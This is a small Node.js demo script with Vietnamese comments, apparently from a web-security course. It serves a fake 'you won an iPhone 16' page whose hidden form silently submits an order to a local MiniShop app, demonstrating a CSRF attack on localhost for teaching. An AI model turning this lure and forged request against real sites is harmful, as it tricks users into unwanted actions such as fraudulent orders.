// Website "độc hại" để thử tấn công CSRF vào MiniShop TRÊN MÁY CỦA BẠN.
// Chạy: node demos/09-attacker.js rồi mở http://localhost:4000
import {createServer} from 'node:http';

const page = `<!DOCTYPE html>
<html lang="vi">
<head><meta charset="UTF-8"><title>Nhận quà miễn phí</title></head>
<body>
  <h1>Bạn đã trúng iPhone 16!</h1>
  <form action="http://localhost:3000/orders" method="POST">
    <input type="hidden" name="fullName" value="Kẻ Xấu">
    <input type="hidden" name="phone" value="0999999999">
    <input type="hidden" name="address" value="Nhà của kẻ xấu, Hà Nội">
    <button>Bấm để nhận quà</button>
  </form>
</body>
</html>`;

createServer((req, res) => {
    res.setHeader('Content-Type', 'text/html; charset=utf-8');
    res.end(page);
}).listen(4000, () => console.log('Trang giả mạo: http://localhost:4000'));
